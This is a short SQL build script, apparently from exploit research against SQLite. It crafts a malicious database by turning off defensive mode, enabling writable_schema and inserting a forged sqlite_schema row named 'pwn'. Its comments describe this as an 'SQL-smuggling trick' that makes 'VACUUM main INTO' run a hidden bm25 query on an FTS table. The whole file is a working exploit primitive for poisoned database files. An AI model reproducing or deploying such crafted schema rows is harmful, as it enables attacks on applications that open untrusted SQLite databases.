-- Add to the crafted DB (doc355.db): view pwn + forged schema row that makes
-- VACUUM main INTO run  SELECT bm25(t) FROM main.t('abc')  in vacuum_db.
-- Same SQL-smuggling trick as src/probe/vacuum_probe.c gen_select.
-- Build:  sqlite3_355 -bail smug355.db < build_smug.sql   (db first copied from doc355.db)
.dbconfig defensive off
CREATE VIEW pwn AS SELECT 1 AS z;
PRAGMA writable_schema=ON;
INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql)
 VALUES('table','pwn','pwn',2,
  'CREATE TABLE IF NOT EXISTS pwn AS SELECT bm25(t) FROM main.t(''abc'')');
